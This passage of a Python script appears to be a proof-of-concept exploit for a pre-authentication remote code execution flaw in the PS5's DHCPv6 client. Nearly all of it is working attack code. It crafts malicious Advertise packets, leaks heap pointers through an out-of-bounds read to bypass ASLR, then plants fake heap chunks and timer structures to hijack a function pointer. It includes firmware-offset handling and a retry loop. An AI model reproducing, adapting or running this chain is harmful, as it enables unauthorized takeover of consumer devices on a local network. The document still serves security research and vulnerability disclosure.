    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 300, 600)
    opt_ia = dhcp6_option(OPT_IA_NA, ia_data)
    opt_st = dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    std_opts = opt_cid + opt_sid + opt_ia + opt_st
    pos = 4 + len(std_opts)

    pad_len = (8 - (pos % 8)) % 8
    opt_pad = dhcp6_option(0x7FFC, b'\x00' * max(pad_len - 4, 0)) \
              if pad_len >= 4 else b''
    pos += len(opt_pad)

    chunk_off = pos + 4
    CHUNK = BUF + chunk_off
    FAKE_USER = CHUNK + 0x18

    t1_off = chunk_off + 56 + 4
    T1 = BUF + t1_off
    nt_off = t1_off + 48 + 4
    NT = BUF + nt_off

    fake_chunk = struct.pack('<QQ', TMR6 - 8, T1)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += struct.pack('<Q', BUF + 0x600)
    fake_chunk += struct.pack('<Q', BUF + 0x700)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += b'\x00' * 8
    assert len(fake_chunk) == 56

    timer1 = bytearray(48)
    struct.pack_into('<Q', timer1, 8, NT)
    struct.pack_into('<Q', timer1, 16, 0)
    struct.pack_into('<Q', timer1, 24, DISP)
    struct.pack_into('<Q', timer1, 32, STRUCT_PTR)

    null_tmr = bytearray(48)
    struct.pack_into('<Q', null_tmr, 16, 0xFFFFFFFFFFFFFFFF)

    opt_chunk = dhcp6_option(0x7FFD, fake_chunk)
    opt_t1 = dhcp6_option(0x7FFE, bytes(timer1))
    opt_nt = dhcp6_option(0x7FF0, bytes(null_tmr))

    dns_opts = b''
    for i in range(9):
        if i < 8:
            s1 = (b'\x20\x01\x0d\x20' + struct.pack('>H', i + 1) +
                  b'\x00' * 8 + b'\x00\x01')
            s2 = b'\x00' * 16
        else:
            s1 = (b'\x20\x01\x0d\xb8' + struct.pack('>H', 9) +
                  b'\x00' * 8 + b'\x00\x01')
            lo = FAKE_USER & 0xFFFFFFFF
            hi = (FAKE_USER >> 32) & 0xFFFFFFFF
            s2 = struct.pack('>II', lo, hi) + b'\x00' * 8
        dns_opts += dhcp6_option(OPT_DNS_SERVERS, s1 + s2)

    base_opts = std_opts + opt_pad + opt_chunk + opt_t1 + opt_nt + dns_opts
    base_len = 4 + len(base_opts)
    target_len = DS_OFF + 0x210 + 8
    ext_needed = target_len - base_len
    opt_ext = dhcp6_option(0x7FF1, b'\x00' * (ext_needed - 4)) \
              if ext_needed > 4 else b''

    pkt = bytearray(dhcp6_msg(DHCP6_ADVERTISE, txid, base_opts + opt_ext))

    msg = message.encode() + b'\x00'
    pkt[DS_OFF:DS_OFF + len(msg)] = msg

    struct.pack_into('<I', pkt, DS_OFF + 0x1c0, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1d4, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1e8, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x200, 1)
    struct.pack_into('<I', pkt, DS_OFF + 0x204, 3)
    struct.pack_into('<Q', pkt, DS_OFF + 0x208, FUNC)

    return bytes(pkt)


# ─── Main ─────────────────────────────────────────────────────────

def main():
    if IS_WINDOWS:
        default_iface = 'Ethernet'
    else:
        default_iface = 'eth0'

    parser = argparse.ArgumentParser(
        description='PS5 DHCPv6 Pre-Auth RCE Proof of Concept')
    parser.add_argument('--iface', default=default_iface,
                        help=f'Network interface name (default: {default_iface}). '
                             f'On Windows use the adapter alias e.g. "Ethernet 7"')
    parser.add_argument('--ifindex', type=int, default=None,
                        help='Interface index (Windows: from Get-NetAdapter, '
                             'bypasses name resolution)')
    parser.add_argument('--firmware', default=DEFAULT_FW,
                        help=f'PS5 firmware version (default: {DEFAULT_FW}, '
                             f'available: {", ".join(FIRMWARE_OFFSETS)})')
    parser.add_argument('--message', default='DHCPv6 RCE - Pre-Auth Network Only',
                        help='Notification message to display on PS5 screen')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Verbose output: log every packet, RA send, '
                             'leak derivation, and timing')
    parser.add_argument('--ra-interval', type=int, default=2,
                        help='Seconds between RA resends while waiting for '
                             'Solicit (default: 2, 0=disable)')
    parser.add_argument('--leak-only', action='store_true',
                        help='Stop after Exchange 1 (OOB read test). '
                             'Prints raw leaked bytes without needing valid '
                             'firmware offsets. Use to test if a new firmware '
                             'is vulnerable to the OOB read.')
    args = parser.parse_args()

    global VERBOSE
    VERBOSE = args.verbose

    fw = load_offsets(args.firmware)

    print('=' * 64)
    print('  PS5 DHCPv6 Pre-Authentication Remote Code Execution')
    print(f'  Firmware {args.firmware} | '
          f'{"Windows" if IS_WINDOWS else "Linux"} | '
          f'No jailbreak required')
    print('=' * 64)

    resolve_interface(args.iface, args.ifindex)

    ll = get_interface_ipv6()
    vprint(f'  [NET] Interface: {_ifname} (index={_ifindex})')
    vprint(f'  [NET] Link-local IPv6: {ll or "NONE — this may prevent DHCPv6 binding"}')
    vprint(f'  [NET] Firmware offsets: {", ".join(f"{k}=0x{v:x}" if isinstance(v, int) else f"{k}={v}" for k, v in fw.items())}')

    sock, ifidx = create_socket()

    ra_iv = args.ra_interval
    print(f'[*] Sending initial Router Advertisement...')
    ra_ok = send_ra()
    if not ra_ok:
        print('[!] Initial RA failed — the PS5 may not start DHCPv6.')
        print('    You can still trigger "Test Internet Connection" manually.')
    else:
        print(f'[+] RA sent (will resend every {ra_iv}s while waiting)'
              if ra_iv > 0 else '[+] RA sent')

    print('\n>>> Trigger "Test Internet Connection" on the PS5 <<<\n')

    # ── Exchange 1: ASLR Bypass ────────────────────────────────────
    N = None
    for attempt in range(15):
        print(f'[*] Exchange 1 — attempt {attempt + 1}/15: waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=30 if attempt == 0 else 12,
                                       ra_interval=ra_iv)
        if not txid:
            print(f'[!] No Solicit received (attempt {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] Got Solicit from {src} (IAID={iaid.hex()}, '
              f'CID={cid[:8].hex()}{"..." if len(cid) > 8 else ""})')

        oob_pkt = craft_oob_advertise(txid, cid, iaid)
        vprint(f'  [SEND] OOB Advertise ({len(oob_pkt)}B) to {src}')
        send_pkt(sock, oob_pkt, src, ifidx)

        _, rt, ro, rs = wait_msg(sock, [DHCP6_REQUEST], timeout=5)
        if not rt:
            print(f'[!] No Request received — PS5 may have ignored our Advertise')
            continue

        addr, pref, valid = extract_ia_addr(ro)
        if not addr:
            print(f'[!] Request has no IA_ADDR — cannot extract leak')
            vprint(f'  [DBG] IA_NA raw: {ro.get(OPT_IA_NA, b"(missing)").hex()}')
            continue

        if args.leak_only:
            fd_lo = struct.unpack('<I', addr[12:16])[0]
            fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
            bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
            fd_val = (fd_hi << 32) | fd_lo
            bk_val = (fd_hi << 32) | bk_lo
            print(f'  [LEAK] Raw IA_ADDR bytes: {addr.hex()}')
            print(f'  [LEAK] pref=0x{pref:08x} valid=0x{valid:08x}')
            print(f'  [LEAK] fd = 0x{fd_val:016x}')
            print(f'  [LEAK] bk = 0x{bk_val:016x}')
            if fd_val > 0x100000000 and bk_val > 0x100000000:
                print(f'  [+] OOB READ CONFIRMED — heap pointers leaked!')
                delta = fd_val - bk_val if fd_val > bk_val else bk_val - fd_val
                print(f'  [+] fd-bk delta = 0x{delta:x}')
            elif fd_val == 0 and bk_val == 0:
                print(f'  [-] No leak — zeroed data (may be patched or wrong heap state)')
            else:
                print(f'  [?] Unexpected values — may need more attempts')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        N, actual_buf_hdr = derive_N(addr, pref, valid, fw)
        if N is None:
            print(f'[!] Leak rejected — sending short Reply to cycle heap state')
            vprint(f'  [HEAP] Replying with 1s lease to free/realloc PS5 buffers')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=1)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        print(f'[+] ASLR bypass: libSceNet base = 0x{N:x}')
        reply_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                 extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
        vprint(f'  [SEND] Short Reply ({len(reply_pkt)}B, lifetime=2s) to {rs}')
        send_pkt(sock, reply_pkt, rs, ifidx)
        print(f'[*] Sent short lease (2s) — waiting for re-solicit...')
        break

    if args.leak_only:
        print(f'\n[*] Leak-only mode — skipping Exchange 2')
        print(f'[*] Ran {min(attempt + 1, 15)} OOB attempts')
        sock.close()
        return 0

    if N is None:
        print('[-] ASLR bypass failed')
        sock.close()
        return 1

    # ── Exchange 2: Code Execution ─────────────────────────────────
    print(f'\n[*] Preparing exploit payload (N=0x{N:x}, buf=N+0x{actual_buf_hdr + 0x28:x})...')

    for attempt in range(8):
        if attempt == 2:
            print('\n>>> Trigger "Test Internet Connection" again <<<\n')

        print(f'[*] Exchange 2 — attempt {attempt + 1}/8: waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=15 if attempt == 0 else 10,
                                       ra_interval=ra_iv)
        if not txid:
            print(f'[!] No Solicit received (attempt {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] Got Solicit from {src}')

        pkt = craft_exploit(N, actual_buf_hdr, txid, cid, iaid, args.message, fw)
        vprint(f'  [SEND] Exploit Advertise ({len(pkt)}B) to {src}')
        vprint(f'  [SEND] Payload targets: timer_mgr=N+0x{fw["timer_mgr"]:x}, '
               f'dispatcher=N+0x{fw["dispatcher"]:x}, '
               f'sendnotif=N+0x{fw["sendnotif"]:x}')
        send_pkt(sock, pkt, src, ifidx)
        print(f'[*] Exploit sent ({len(pkt)} bytes)')

        wait_msg(sock, [DHCP6_REQUEST], timeout=3)

        print(f'[*] Checking system stability...')
        ping_target = f'{src.split("%")[0]}%{_ifname}'
        time.sleep(2)
        alive = ping_alive(ping_target)
        print(f'[*] System {"ALIVE" if alive else "DEAD"} at +2s')

        if alive:
            for t in [5, 10]:
                time.sleep(3)
                a = ping_alive(ping_target, timeout=1)
                print(f'[*] System {"ALIVE" if a else "DEAD"} at +{t}s')
                if not a:
                    break

            print('\n' + '=' * 64)
            print(f'  Notification message sent: "{args.message}"')
            print('  Check the PS5 screen for the popup notification.')
            print('=' * 64)
        else:
            print('[-] System crashed — exploit may have failed')
            vprint(f'  [DBG] Exploit packet was {len(pkt)}B, '
                   f'DS_OFF=0x{DS_OFF:x}')

        break

    sock.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
